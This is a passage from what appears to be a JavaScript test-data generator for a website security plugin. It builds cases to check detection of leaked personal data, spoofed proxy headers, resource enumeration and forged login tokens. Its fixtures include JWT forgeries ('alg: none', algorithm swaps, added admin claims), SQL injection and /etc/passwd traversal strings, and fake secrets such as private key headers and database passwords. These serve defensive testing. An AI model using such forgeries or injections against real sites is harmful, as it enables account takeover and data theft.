    counted: Array.from({ length: 400 }, (_, seed) => countedPlayed(seed + 1)),
    connected: [
        ["203.0.113.5", {}], ["203.0.113.5", { via: "" }], ["203.0.113.5", { via: " ", "x-forwarded-host": "" }], ["203.0.113.5", { "x-forwarded-for": "203.0.113.5" }], ["203.0.113.5", { "x-forwarded-for": "192.0.2.66, 203.0.113.5" }], ["203.0.113.5", { "x-forwarded-for": "203.0.113.5, 192.0.2.66" }], ["203.0.113.5", { "x-forwarded-for": "192.0.2.66" }], ["203.0.113.5", { "x-forwarded-for": "" }], ["203.0.113.5", { "x-real-ip": "203.0.113.5" }], ["203.0.113.5", { "x-real-ip": "192.0.2.66" }],
        ["203.0.113.5", { "x-forwarded-for": "192.0.2.66", "x-real-ip": "203.0.113.5" }], ["203.0.113.5", { via: "1.1 x" }], ["203.0.113.5", { "x-forwarded-proto": "https" }], ["203.0.113.5", { "x-forwarded-proto": "https", "x-forwarded-for": "203.0.113.5:4711" }], ["2001:db8:1:2::5", { "x-forwarded-for": "2001:db8:1:2::77" }], ["2001:db8:1:2::5", { "x-forwarded-for": "2001:db8:1:3::5" }], ["::ffff:203.0.113.5", { "x-forwarded-for": "203.0.113.5" }],
        ["203.0.113.5", { "x-real-ip": "127.0.0.1" }], ["203.0.113.5", { "x-forwarded-for": "127.0.0.1" }], ["203.0.113.5", { "x-forwarded-for": "10.0.0.7, 192.168.1.1" }], ["203.0.113.5", { "x-forwarded-for": "192.0.2.66, 10.0.0.9" }], ["203.0.113.5", { "x-forwarded-for": "10.0.0.7, 203.0.113.5" }], ["203.0.113.5", { "x-forwarded-for": "10.0.0.7", via: "1.1 x" }], ["203.0.113.5", { "x-forwarded-for": "10.0.0.7", "x-real-ip": "203.0.113.5" }], ["203.0.113.5", { "x-forwarded-for": "10.0.0.7", "x-real-ip": "192.0.2.66" }], ["203.0.113.5", { "x-real-ip": "nonsense" }],
        ["104.16.0.9", { "cf-connecting-ip": "203.0.113.5", "x-forwarded-for": "203.0.113.5" }], ["104.16.0.9", { "x-forwarded-for": "104.16.0.9" }], ["10.0.0.1", { "x-forwarded-for": "203.0.113.5" }], ["", { "x-forwarded-for": "203.0.113.5" }],
    ].map(([connected, headers]) => { const { clientIp, vouched } = core.visitorConnected(connected, H(headers)); return [connected, headers, [clientIp, vouched]]; }),
    leaks: [
        ["/", "text/html", "<p>ana@example.com</p>", "shop.example.com"], ["/api/customers", "application/json", JSON.stringify(Array.from({ length: 12 }, (_, n) => ({ email: `person${n}@mail${n}.net` }))), "shop.example.com"], ["/team", "text/html", "a@b.co b@b.co c@b.co", "shop.example.com"], ["/api/x", "application/json", '{"password_hash":"$2y$10$abcdefghijklmnopqrstuv"}', "shop.example.com"], ["/backup.zip", "application/zip", "", "shop.example.com"], ["/robots.txt", "text/plain", "x", "shop.example.com"],
        ["/x", "text/html", "<b>Fatal error</b>: Uncaught PDOException: SQLSTATE[42000] in /var/www/html/x.php", "shop.example.com"], ["/x", "text/html", "You have an error in your SQL syntax", "shop.example.com"], ["/x", "text/plain", "-----BEGIN RSA PRIVATE KEY-----", "shop.example.com"], ["/contact", "text/html", "info@shop.example.com help@shop.example.com", "www.shop.example.com:443"], ["/x.sql", "text/plain", "CREATE TABLE `a` (\nINSERT INTO `a` VALUES (1);", "shop.example.com"], ["/api/prices", "application/json", '[{"price":12}]', "shop.example.com"],
        ["/people", "text/html", Array.from({ length: 40 }, (_, n) => `person${n}@mail${n}.net`).join(" "), "shop.example.com"], ["/debug.log", "text/plain", "x", "shop.example.com"],
        ["/help/databases", "text/html", "Type CREATE TABLE people (id INT); to make a table, and SELECT to read one.", "shop.example.com"], ["/help/databases", "text/html", "Type INSERT INTO people VALUES (1); to add a row.", "shop.example.com"], ["/x", "text/html", "<p>secret_key: none</p>", "shop.example.com"], ["/x", "application/json", '{"secret_key":"abcdefghijklmnop"}', "shop.example.com"],
        ["/files/customers.csv", "text/csv", "name,town\nAna,Rome", "shop.example.com"], ["/files/list", "application/csv; charset=utf-8", "a,b", "shop.example.com"], ["/files/prices.pdf", "application/pdf", "", "shop.example.com"], ["/api/x", "application/json", '{"telefono":"+34 600 100 200"}', "shop.example.com"], ["/api/x", "application/json", '{"birth_date":"1980-01-01"}', "shop.example.com"],
        ["/x", "text/x-component", '1:{"phone":"600100200"}', "shop.example.com"], ["/x", "", "DB_PASSWORD=abcdefgh", "shop.example.com"], ["/api/x", "text/plain", "ana@mail.net", "shop.example.com"], ["/api/x", "application/json", '{"mail":"ana@shop.example.com"}', "shop.example.com"], ["/backup.zip", "text/html", "<h1>Not found</h1>", "shop.example.com"],
        ["/api/x", "application/json", '{"error":"relation \\"customers\\" does not exist"}', "shop.example.com"], ["/api/x", "application/json", '{"query":"select * from customers where id = $1"}', "shop.example.com"], ["/api/x", "application/json", '{"name":"PrismaClientKnownRequestError"}', "shop.example.com"], ["/api/x", "application/json", '{"delivery_address":"3 Mill Lane, Leeds"}', "shop.example.com"], ["/api/shops", "application/json", '[{"name":"Shop Leeds","address":"3 Mill Lane, Leeds"}]', "shop.example.com"], ["/x", "text/html", "ERROR: syntax error at or near", "shop.example.com"],
    ].flatMap(([p, type, text, host]) => [false, true].map((isPublic) => [p, type, text, host, isPublic, leaks.givesAway(p, type, text, host, isPublic)])),
    peoples: [
        ["/api/orders", "application/json", '[{"id":1041,"total":12,"town":"Rome"}]'], ["/api/orders", "application/json", "[]"], ["/api/orders/1041", "application/json", '{"id":1041,"open":true}'], ["/api/orders/1041", "application/json", '{"id":1041,"open":true,"for":"Ana","town":"Rome"}'], ["/api/orders", "application/json", '{"error":"none"}'], ["/api/products", "application/json", '[{"id":1,"name":"Gloves","price":3}]'],
        ["/orders/1041", "text/html", "<p>Order 1041 for Ana</p>"], ["/orders", "text/html", "<p>Orders</p>"], ["/account", "text/html", "<p>You</p>"], ["/api/clientes", "text/plain", "one two three four five six"], ["/api/clientes", "text/plain", "none here"], ["/api/pedidos/7", "application/json", "null"], ["/api/pedidos/7", "application/json", '"x"'], ["/api/pedidos/7", "application/json", '["a","é","bb","cc","dd"]'], ["/api/users", "application/json", '{"a":{"b":{"c":{"d":{"e":{"f":{"g":{"h":{"i":"too deep","j":1,"k":2}}}}}}}}}'],
        ["/api/orders", "text/html", "<p>x</p>"], ["/v1/invoices/9f1c2d3e-4b5a-4c6d-8e7f-0a1b2c3d4e5f", "application/json", '{"n":1,"m":2,"o":0,"p":3}'], ["/facturas/9", "text/html; charset=utf-8", "<p>x</p>"], ["/orders/1041", "application/json", '{"a":1,"b":2,"c":3}'],
        ...["/api/customer-list", "/api/export-customers", "/api/getAllUsers", "/api/v1/userList", "/api/crm/contacts", "/api/order_details", "/api/user-agents", "/api/client-config", "/api/order-status", "/api/staffing", "/api/contact", "/order-details/1041", "/data/clientes.json"].map((at) => [at, "application/json", '[{"id":1,"name":"Ana","town":"Leeds"},{"id":2,"name":"Ben","town":"York"}]']),
    ].map(([p, type, text]) => { const { record } = hunt.shapeOf(p); return [p, hunt.isApi(p), record, type, text, leaks.isPeoples(p, hunt.isApi(p), record, type, text)]; }),
    kinds: each(["text/html", " text/html; charset=utf-8", "application/xhtml+xml", "text/x-component", "text/event-stream", "multipart/x-mixed-replace; boundary=x", "application/json", "application/ld+json", "image/png", "", "application/pdf", "text/csv", "application/xml"], (type) => [leaks.isPage(type), leaks.isStream(type), leaks.isText(type)]),
    told: each(["", "a=1", "token=abc", "a=1&reset_token=abc&b=2", "code=9f3a", "zipcode=28001", "t=x", "tab=x", "email=ana%40mail.net", "X-Amz-Signature=abc&X-Amz-Date=1", "token=", "token", "token=%27+OR+1=1", "key=..%2F..%2Fetc%2Fpasswd", "to%6Ben=abc", "state=x&&code=y", "q=token", "nonce=3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c&rid=1", "_wpnonce=a1b2c3", "passwordless=1", "id=1%27%20OR%20%271%27=%271&session=9", "mode=x&oobCode=ABC", "__clerk_ticket=abc&verification_code=1&my-otp=2&zip.code=3"], (query) => hunt.withoutSecrets("?" + query).slice(1)),
    toldPaths: each(["/", "/pricing", "/api/orders/1041", "/api/v1/orders/3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c", "/blog/how-to-build-a-website-in-2024-a-guide/", "/reset-password/9f8e7d6c5b4a39281706f5e4d3c2b1a0", "/reset-password/form", "/auth/verify/831204/done", "/auth/verify/12", "/share/3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c", "/l/eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.x-y", "/unsubscribe/ana%40mail.net", "/u/ana@mail.net/orders", "/reset/1%27%20OR%20%271%27=%271", "/files/..%2F..%2Fetc%2Fpasswd", "/x/abcdefghijklmnopqrstuvwxyz", "/x/abcdefgh12345678"], (pathname) => hunt.pathWithoutSecrets(pathname)),
    known: (() => {
        const ranges = ["66.249.64.0/19", "157.55.39.0/24", "2001:4860:4801::/48", "0.0.0.0/0", "10.0.0.0/8", "nonsense", "1.2.3.4", "1.2.3.4/33", "::/0", "40.77.167.0/24", "66.249.66.0/27", "66.249.70.4/32", "2001:4860:4801:10::/64", "157.55.39.0/25"];
        const list = known.knownFrom(ranges);
        return { ranges, asked: each(["66.249.64.1", "66.249.95.255", "66.249.96.0", "66.249.63.255", "157.55.39.77", "2001:4860:4801:10::1", "2001:4860:4802::1", "8.8.8.8", "10.1.2.3", "nonsense", "", "66.249.66.3", "66.249.66.200", "66.249.90.1", "157.55.39.200", "2001:4860:4801:11::1", "1.2.3.4"], (address) => list.includes(address)) };
    })(),
};

// What somebody is signed in with, and whether they said their name for it: what stands for it is the same in both languages, by which every copy of the plugin on a website knows it.
const nameOfOne = (text) => sha256(`cantic-decoy-login:${SITE_KEY}:${text}`).slice(0, 16);
const asOne = ({ text, called }) => [nameOfOne(text), called];
const JWT = (said, sign = sha256(JSON.stringify(said))) => `${Buffer.from('{"alg":"HS256","typ":"JWT"}').toString("base64url")}.${Buffer.from(JSON.stringify(said)).toString("base64url")}.${sign}`;
const [DRAWN, DRAWN_TOO] = [Buffer.from(sha256("one thing")).toString("base64url").slice(0, 32), sha256("another thing")];
const [A_UUID, AN_HOUR] = ["3f2b8c1e-5d47-4a90-9c36-7e1f0b2d8a54", { iat: 1_800_000_000, exp: 1_800_003_600 }];
const TOKENS = [
    { sub: "42", ...AN_HOUR }, { sub: "42", sid: A_UUID, ...AN_HOUR }, { sid: A_UUID, ...AN_HOUR }, { sub: "company-7", email: "ana@mail.net", sid: A_UUID, ...AN_HOUR }, { sub: "abc123@clients", gty: "client-credentials", ...AN_HOUR }, { sub: "app-17", azp: "app-17", ...AN_HOUR }, { sub: 42, uid: 7, ...AN_HOUR },
    { sub: "guest-12345", ...AN_HOUR }, { sub: "staff", ...AN_HOUR }, { sub: "user-9", iat: AN_HOUR.iat, exp: AN_HOUR.iat + 365 * 86400 }, { sub: "user-9" }, { sub: "user-9", nbf: AN_HOUR.iat, exp: String(AN_HOUR.exp) }, { iss: "https://a.example", user_id: "u1", session_id: "sess_0a1b2c3d4e5f6071", ...AN_HOUR }, { iss: "https://a.example", sub: "ünï-1", ...AN_HOUR },
    { sub: "ana@mail", ...AN_HOUR }, { sub: "ana@mail.net", ...AN_HOUR }, { sub: ["7"], ...AN_HOUR }, { sub: null, userId: "u-7", ...AN_HOUR }, { idtyp: "app", sub: "x1", ...AN_HOUR },
].map((said) => JWT(said));
/** Tokens of one website, and what somebody makes of them: with other words, another way of signing, or no signature (plugin/test/tokens.test.ts). */
const IN_LETTERS = (what) => Buffer.from(JSON.stringify(what)).toString("base64url");
const WRITTEN = (head, said, sign = sha256(JSON.stringify([head, said]))) => `${IN_LETTERS(head)}.${IN_LETTERS(said)}.${sign}`;
const MADE_OF = (token, head, said, sign = token.split(".")[2]) => {
    const [first, second] = token.split(".").slice(0, 2).map((part) => JSON.parse(Buffer.from(part, "base64url")));
    return WRITTEN({ ...first, ...head }, { ...second, ...said }, sign);
};
const RS = { alg: "RS256", typ: "JWT", kid: "key-1" };
const THEIR_OWN = ["ana", "ben", "cleo"].flatMap((sub) => [0, 600].map((later) => WRITTEN(RS, { sub, role: "customer", iat: AN_HOUR.iat + later, exp: AN_HOUR.exp + later, jti: `${sub} ${later}` })));
const FORGERIES = [
    ...THEIR_OWN,
    ...THEIR_OWN.flatMap((token) => [[{}, { sub: "dora" }], [{ kid: "key-2" }, {}], [{ alg: "HS256" }, {}, sha256("a key that everybody may read")], [{ alg: "HS512" }, { sub: "dora" }, sha256("and once more")], [{ alg: "ES256" }, {}, sha256("made by the website as well")], [{ alg: "none" }, { sub: "dora" }, ""], [{ alg: "None" }, { sub: "dora", admin: true }], [{ alg: "" }, {}, ""]].map((other) => MADE_OF(token, ...other))),
    ...["ana", "ben", "cleo"].map((sub) => WRITTEN(RS, { sub }, sha256("the same under everything"))), ...["ana", "ben"].map((sub) => WRITTEN(RS, { sub }, "SIGNATURE_REMOVED_BY_GOOGLE")),
    WRITTEN({ alg: "none" }, { cart: 7, sum: 12, currency: "EUR" }, ""), WRITTEN({ alg: "none" }, { sub: "guest", role: "guest" }, ""), WRITTEN({ alg: "ES256" }, { sub: "ana", role: "customer" }),
];
const ODDLY_WRITTEN = [
    "", "a.b.c", DRAWN, `${IN_LETTERS(RS)}.${IN_LETTERS({ sub: "x" })}`, `${THEIR_OWN[0]}.${DRAWN}`, `${IN_LETTERS([1])}.${IN_LETTERS({})}.x`, `${IN_LETTERS({ a: 1 })}.${IN_LETTERS({ sub: "x" })}.x`, `${IN_LETTERS({ typ: "jwt" })}.${IN_LETTERS({ sub: "x" })}.x`, `${IN_LETTERS(RS)}.${btoa("hello")}.x`,
    `${IN_LETTERS(RS)}==.${IN_LETTERS({ sub: "x" })}=.x=`, `${IN_LETTERS(RS)}===.${IN_LETTERS({ sub: "x" })}.x`, `${btoa(JSON.stringify(RS))}.${btoa(JSON.stringify({ sub: "~~~???>>>" }))}.${DRAWN}`, `${IN_LETTERS({ alg: 7, kid: 12 })}.${IN_LETTERS({ sub: null, 7: "x", "": 1 })}.${DRAWN}`,
    `${IN_LETTERS({ alg: { a: 1 }, kid: true })}.${IN_LETTERS({ sub: "Ñandú 日本" })}.${DRAWN}`, ` ${THEIR_OWN[0]}`, `${THEIR_OWN[0]}\n`, `${IN_LETTERS({ alg: " None " })}.${IN_LETTERS({ sub: "x" })}.`, WRITTEN(RS, { much: "x".repeat(8000) }), `eyJ.${IN_LETTERS({ sub: "x" })}.x`, `${IN_LETTERS(RS)}..${DRAWN}`,
];
/** One website after the other, each for a while: which tokens it is seen to make, and which ones it is shown, by a tool or two that somebody runs by hand and by everybody else. */
function forgeriesPlayed(seed, many) {
    let state = seed;
    const draw = (below) => ((state = (Math.imul(state, 1103515245) + 12345) >>> 0), Math.floor((state / 4294967296) * below));
    const [itself, marks] = [tokens_.createTokens(), new Map(FORGERIES.map((token, at) => [logins.longMarkOf(token), at]))];
    return Array.from({ length: many }, () => {
        const [at, called] = [draw(3) > 0 ? draw(THEIR_OWN.length) : draw(FORGERIES.length), draw(5) === 0 ? "session" : ""];
        if (draw(3) === 0) {
            const isHandedOut = draw(3) > 0;
            itself.makes([{ mark: 0, text: FORGERIES[at], called }], isHandedOut);
            return ["makes", at, called, isHandedOut];
        }
        const [hand, login, which] = [["", "one", "two"][draw(3)], draw(4) === 0 ? undefined : at, draw(2) === 0 ? at : draw(FORGERIES.length)];
        const forged = itself.forgedIn(() => [tokens_.tokenOf(FORGERIES[which], called)].filter((one) => one !== null), hand, () => login);
        return ["shows", which, called, hand, login ?? null, forged === undefined ? null : [marks.get(forged.mark), marks.get(forged.own), forged.login ?? null, forged.isOneOfSeveral]];
    });
}
/** The things of one website: each is somebody's, all of them are asked for by all, and some have a name that nobody can guess. */
const THINGS = [
    ...Array.from({ length: 12 }, (_, nth) => `/api/letters/${1001 + nth}`), ...Array.from({ length: 12 }, (_, nth) => `/api/files/${sha256(`file ${nth}`).slice(0, 24)}`),
    ...Array.from({ length: 6 }, (_, nth) => `/api/teams/${1 + (nth % 2)}/bills/${70 + nth}`), ...["/api/teams/1", "/api/teams/2/members", "/api/me", "/api/letters", "/"],
];
/**
 * One hand after the other: what the website told a tool that shows the logins of a few people, some of whom have two, and which of them the plugin then says have been at it (hands.ts). In some
 * of these everybody asks for anything, in others somebody goes through all there is with one login after the other, or reads what is theirs and now and then what another one has just read.
 */
function handsPlayed(seed, many) {
    let state = seed * 7919;
    const draw = (below) => ((state = (Math.imul(state, 1103515245) + 12345) >>> 0), Math.floor((state / 4294967296) * below));
    const clock = { at: 1_810_000_000_000 };
    const hands = createHands(() => clock.at);
    const [kind, people, oddOneIn] = [seed % 3, draw(17) === 0 ? 9 : 2 + draw(3), [1e9, 1e9, 60, 12][draw(4)]];
    const [nos, isTheirs, read] = [[[403], [404], [401], [403, 404, 401]][draw(4)], (at, whose) => THINGS[at].split("/").length < 4 || at % people === whose, []];
    return Array.from({ length: many }, (_, step) => {
        clock.at += [1, 2, 5, 20, draw(6) === 0 ? 500 : 9][draw(5)] * 1000;
        let [at, whose] = [draw(THINGS.length), draw(people)];
        if (kind === 1) {
            [at, whose] = [step % THINGS.length, Math.floor(step / THINGS.length) % people];
        } else if (kind === 2 && draw(3) === 0 && read.length > 0) {
            at = read[Math.max(0, read.length - 1 - draw(8))];
        } else if (kind === 2) {
            at = THINGS.findIndex((_, nth) => nth >= at && isTheirs(nth, whose));
        }
        const [id, host, method] = [whose * 2 + (draw(6) === 0 ? 1 : 0), draw(30) === 0 ? "two.shop.test" : "shop.test", draw(12) === 0 ? ["POST", "DELETE"][draw(2)] : ["GET", "GET", "HEAD"][draw(3)]];
        const status = draw(oddOneIn) === 0 ? [200, 401, 403, 404, 410, 500, 304][draw(7)] : isTheirs(at, whose) ? 200 : nos[draw(nos.length)];
        status === 200 && read.push(at);
        const said = hands.answered("a tool", { host, pathname: THINGS[at], method }, { id, whose, name: `name ${id}` }, status).map((one) => one.id);
        const rests = said.length === 0 ? 0 : draw(3) * 30;
        if (said.length > 0) {
            hands.forget("a tool", rests * 1000);
        }
        return [clock.at / 1000, host, at, method, id, whose, status, said.sort((one, other) => one - other), rests];
    });
}
/**
 * Days on which people and programs reach a website by a server on the way or past it, and whose request each of them is where nobody has said what stands in front, or its owner that nothing does
 * (street.ts). The PHP plugin writes down no more of it than it takes to know, and that twice a day: so there are no more people than that, and hours without anybody between them.
 */
function streetPlayed(seed) {
    let state = seed * 104729;
    const draw = (below) => ((state = (Math.imul(state, 1103515245) + 12345) >>> 0), Math.floor((state / 4294967296) * below));
    const clock = { at: 1_810_000_000_000 };
    const whose = createStreet(() => clock.at);
    const [people, through, isOpen] = [1 + draw(12), [0, 0, 1, 2][draw(4)], seed % 4 === 3];
    // All people with the same browser, or some of them with others.
    const person = () => ({ ...says("none", "document"), ...(seed % 2 === 0 ? {} : { "user-agent": `Mozilla/5.0 (Macintosh) Chrome/${140 + draw(3 + (seed % 7))}`, "accept-language": ["en", "es-ES,es;q=0.9"][draw(2)] }) });
    const wrote = () => [{}, { via: "1.1 x" }, { "x-forwarded-for": `192.0.2.${draw(200)}` }, { "x-real-ip": "66.249.66.1" }, { "x-forwarded-proto": "https" }, { "cf-connecting-ip": "66.249.66.1" }, { via: "" }, { "x-forwarded-for": "10.0.0.7" }][draw(8)];
    return [isOpen, Array.from({ length: 90 }, (_, nth) => {
        const later = nth % 30 === 0 && nth > 0 ? [0, 13, 25][draw(3)] * 3600 + 60 : draw(60);
        clock.at += later * 1000;
        const [address, headers] = [
            () => [`198.51.${draw(people)}.7`, person()],
            () => (through === 0 ? [["127.0.0.1", "10.0.0.2", "104.16.0.9"][seed % 3], { ...person(), ...wrote() }] : [`192.0.2.${10 + draw(through)}`, { ...person(), via: "1.1 proxy.company.test" }]),
            () => ["203.0.113.9", { "user-agent": "python-requests/2.32", ...wrote() }],
            () => [["104.16.0.9", "10.0.0.4", ""][draw(3)], { "user-agent": "curl/8.7", ...wrote() }],
        ][(seed % 3 === 0 ? [0, 1, 1, 1, 1, 2, 2, 3] : [0, 0, 0, 1, 2, 2, 2, 3])[draw(8)]]();
        const { clientIp, vouched, isManys } = whose(address, H(headers), isOpen);
        return [later, address, headers, [clientIp, vouched, isManys === true]];
    })];
}

/**
 * Days on which people and programs come by as many servers as the owner counted, or by more, and whose request each of them is (createCount in street.ts). The PHP plugin writes down no more of it
 * than it takes to know, and that twice a day: so there are no more people than that, and hours without anybody between them.
 */
function countedPlayed(seed) {
    let state = seed * 104723;
    const draw = (below) => ((state = (Math.imul(state, 1103515245) + 12345) >>> 0), Math.floor((state / 4294967296) * below));
    const clock = { at: 1_810_000_000_000 };
    const whose = createCount(() => clock.at);
    const [servers, people, odd, connected] = [1 + draw(2), 1 + draw(5), draw(4), ["10.0.0.2", "127.0.0.1", "192.0.2.200", "104.16.0.9"][draw(4)]];
    // What the servers in front write down of somebody: as many as were counted, the last of them itself as well, one of many, the visitor twice, or nothing.
    const chain = [(who) => [who], (who) => [who, "192.0.2.10"], (who) => [who, `192.0.2.${20 + draw(4)}`], (who) => [who, who], (who) => [who, "104.16.0.9"], () => []][draw(6)];
    const usual = (who) => [...chain(who), ...Array.from({ length: servers - 1 }, () => "10.0.0.9")];
    return [servers, Array.from({ length: 90 }, (_, nth) => {
        const later = nth % 30 === 0 && nth > 0 ? [0, 13, 25][draw(3)] * 3600 + 60 : draw(60);
        clock.at += later * 1000;
        const who = [`198.51.${draw(people)}.7`, `2001:db8:${draw(people)}::${1 + draw(9)}`, "203.0.113.9", "10.0.0.7"][[0, 0, 0, 1, 2, 2, 3][draw(7)]];
        const hops = [() => usual(who), () => [who], () => ["1.1.1.1", ...usual(who)], () => [who, ...usual(who)]][draw(4) === 0 ? draw(4) : odd === 3 ? 0 : [0, 0, 1, 2][draw(4)]]();
        const via = [undefined, undefined, "1.1 x", "1.1 x, 1.1 Caddy", "1.1 a, 1.1 b, 1.1 c", ""][draw(6)];
        // All people with the same browser, or some of them with others, which one of them might also make up.
        const browser = seed % 2 === 0 ? {} : { "user-agent": `Mozilla/5.0 (Macintosh) Chrome/${140 + draw(3 + (seed % 7))}`, "accept-language": ["en", "es-ES,es;q=0.9"][draw(2)] };
        const sent = [{ ...says("none", "document"), ...browser }, { ...says("none", "document"), ...browser }, { "user-agent": "python-requests/2.32" }, { "user-agent": "ShopApp/4.2", authorization: "Bearer good" }, { "user-agent": "GoogleHC/1.0" }][draw(5)];
        const headers = { ...sent, ...(hops.length === 0 ? {} : { "x-forwarded-for": hops.join(", ") }), ...(via === undefined ? {} : { via }), ...(draw(9) === 0 ? { "cf-connecting-ip": "203.0.113.5" } : {}) };
        const { clientIp, vouched, isManys } = whose(servers, H(headers));
        return [later, connected, headers, [clientIp, vouched, isManys === true]];
    })];
}
const HANDS_PLAYED = Array.from({ length: 1200 }, (_, seed) => handsPlayed(seed + 1, 120));
/** What a website said along with one answer after the other, to whom and where: what all of them say, what is another thing every time, and what is somebody's. */
const [ID, TOOK] = [(at) => { const all = sha256(`answer ${at}`); return `${all.slice(0, 8)}-${all.slice(8, 12)}-4${all.slice(13, 16)}-a${all.slice(17, 20)}-${all.slice(20, 32)}`; }, (at) => `0.0${10000 + ((at * 7919) % 90000)}`];
const HOUSES = [
    (at) => [["X-Powered-By", "PHP/8.2.1"], ["X-Frame-Options", "DENY"], ["Set-Cookie", `sid=${ID(at)}`], ["X-Request-Id", ID(at)], ["Content-Type", "text/html"]],
    (at) => [["x-request-id", ID(at)], ["X-Runtime", TOOK(at)], ["Vary", "Origin"], ["vary", at % 5 === 0 ? "Accept" : "Accept-Encoding"], ["X-Served-By", `web-${at % 3}`], ["Link", "</wp-json/>"], ["Cache-Control", "public, max-age=60"]],
    (at) => [["Content-Security-Policy", `default-src 'self'; script-src 'nonce-${Buffer.from(sha256(`nonce ${at}`).slice(0, 18), "hex").toString("base64")}'`], ["X-Client-IP", `203.0.113.${10 + (at % 80)}`], ["X-Took", `${at % 40} ms`], ["Content-Language", "en"], ["X-Accel-Expires", "60"]],
    (at) => [["X-App", at < 40 ? "1.0" : "1.1"], ["X-Country", ["RS", "GB", "ES"][at % 3]], ["X-Long", "a".repeat(at % 2 === 0 ? 2048 : 2049)], ["X-Empty", ""], ["X-Number", String(at)], ["Traceparent", `00-${sha256(`trace ${at}`).slice(0, 32)}-${sha256(`span ${at}`).slice(0, 16)}-01`]],
    (at) => (at % 7 === 0 ? [] : [["Server", "gunicorn"], ["Refresh", "5"], ["x-shop", at % 2 === 0 ? "yes" : "no"]]),
];
const KINDS = ["text/html; charset=UTF-8", "application/json", "application/problem+json", "text/x-component", " APPLICATION/JSON"];
/** One of them for a while: each step an answer that it gave, or what is known by then of one kind of answer. */
function housePlayed(seed, many) {
    let state = seed;
    let clock = 1_810_000_000;
    const draw = (below) => ((state = (Math.imul(state, 1103515245) + 12345) >>> 0), Math.floor((state / 4294967296) * below));
    const [itself, says, visitors, every] = [createHouse(() => clock * 1000, (list) => list[0]), HOUSES[seed % HOUSES.length], 2 + draw(20), 1 + draw(90)];
    return Array.from({ length: many }, (_, at) => {
        clock += 1 + draw(every);
        const type = KINDS[draw(KINDS.length)];
        if (draw(4) === 0) {
            const known = itself.says(type);
            return [clock, type, known === undefined ? null : [known.headers, known.like.map(([name]) => name)]];
        }
        const [pathname, whom, lines] = [`/page-${draw(visitors)}`, `198.51.100.${draw(visitors)}`, says(at)];
        itself.hears(type, pathname, () => whom, () => lines);
        return [clock, type, pathname, whom, lines];
    });
}
const SIGNED_IN_WITH = [
    ...[DRAWN, DRAWN_TOO, `"${DRAWN}"`, encodeURIComponent(`${DRAWN}+/=`), `${DRAWN}%`, "%E0%A4%A", "short", "demo-customer-ana-is-in", "a".repeat(40), "QWErtyUIOpasDFGhjkLZXcvbNM", A_UUID, `ana|1800000000|${DRAWN}|${DRAWN_TOO}`, "x1Y".repeat(4000)].map((value) => [{ cookie: `session=${value}` }, ""]),
    ...TOKENS.flatMap((token) => [[{ authorization: `Bearer ${token}` }, ""], [{ cookie: `theme=dark; token=${token}; lang=es` }, ""]]),
    ...["a.b.c", `${DRAWN}.${DRAWN}.${DRAWN}`, `${btoa("[1,2,3,4]").replace(/=/g, "")}.${btoa('["a1","b2","c3"]').replace(/=/g, "")}.${DRAWN}`, `eyJhbGciOiJIUzI1NiJ9..${DRAWN}`, `eyJhbGciOiJIUzI1NiJ9.abcde.${DRAWN}`].map((token) => [{ authorization: `Bearer ${token}` }, ""]),
    [{ cookie: `csrf_token=${DRAWN}; _ga=${DRAWN}; XSRF-TOKEN=${DRAWN}; sid = ${DRAWN_TOO} ;x; =${DRAWN}` }, ""], [{ "x-api-key": DRAWN, authorization: `Basic ${btoa(`ana:${DRAWN}`)}` }, `token=${DRAWN_TOO}&page=${DRAWN}`], [{ authorization: DRAWN }, `api_key=${DRAWN}&key=${encodeURIComponent(DRAWN_TOO)}`], [{}, ""],
    [{ cookie: Array.from({ length: 30 }, (_, at) => `c${at}=${sha256(`cookie ${at}`)}`).join("; ") }, ""],
];
const [ON_THE_WAY, IN_PARTS] = ["----x7", (fields) => `${Object.entries(fields).map(([name, value]) => `------x7\r\nContent-Disposition: form-data; name="${name}"\r\n\r\n${value}\r\n`).join("")}------x7--\r\n`];
const TYPED_IN = [
    ...['{"email":"ana@mail.net","password":"x"}', '{"user":{"email":"ana@mail.net","password":"x"}}', '{"data":{"attributes":{"password":"x","userEmail":"Ana@Mail.net "}}}', '{"credentials":[{"login":"ana","secret":"x"}]}', '{"nombreUsuario":"ana","contrasena":"x"}', '{"username":"eve","email":"made-up@mail.net","password":"x"}', '{"phone":600111222,"password":"x"}',
        '{"email":"ana.lópez@mail.net"}', '{"email":" ANA.LÓPEZ@MAIL.net"}', '{"email":"ana.lo\u0301pez@mail.net"}', '{"email":"a\u200bna@mail.net"}', '{"client_id":"app-1","client_secret":"x"}', '{"password":"x"}', "[]", "{", "", '"ana"', `{"email":"${"a".repeat(400)}"}`, '{"a":{"a":{"a":{"a":{"a":{"a":{"a":{"email":"deep@mail.net"}}}}}}}}'].map((text) => ["application/json", text]),
    ...["email=ana%40mail.net&password=x&remember=1", "user%5Bemail%5D=ana%40mail.net&user%5Bpassword%5D=x", "log=ana&pwd=x&wp-submit=Log+In", "usuario=ana+maria&clave=x", "code=123456", "correo_electronico=ana%40mail.net"].map((text) => ["application/x-www-form-urlencoded", text]),
    [`multipart/form-data; boundary=${ON_THE_WAY}`, IN_PARTS({ "1_email": "ana@mail.net", "1_password": "x", 0: '["$K1"]' })], [`multipart/form-data; boundary="${ON_THE_WAY}"`, IN_PARTS({ username: "ana" })],
];
const SAID_BACK = [
    { token: DRAWN }, { access_token: DRAWN, refreshToken: DRAWN_TOO, token_type: "Bearer", expires_in: 3600 }, { data: { session: { sid: DRAWN, csrfToken: DRAWN_TOO }, user: { id: DRAWN_TOO } } }, [{ jwt: TOKENS[0] }], { ok: true }, { token: "short" },
].map((said) => JSON.stringify(said));
/** Every sign there is, by the words that the JavaScript plugin has for it, and one that nobody knows. */
const EVERY_SIGN = [.../const BECAUSE: Record<Sign, string> = {([^]*?)\n};/.exec(fs.readFileSync(path.join(root, "src/because.ts"), "utf8"))[1].matchAll(/^    "?([a-z-]+)"?: "/gm)].map(([, sign]) => sign).concat("made-up");
Object.assign(small, {
    because: EVERY_SIGN.map((sign) => [sign, "/api/$1/PATH", because(sign, "/api/$1/PATH", "your site")]),
    signedInWith: SIGNED_IN_WITH.map(([headers, query]) => [headers, query, logins.thingsIn(H(headers), new URL(`https://shop.example.com/x?${query}`)).map(asOne)]),
    tokens: [...FORGERIES, ...TOKENS, ...ODDLY_WRITTEN].map((value) => {
        const token = tokens_.tokenOf(value, "session");
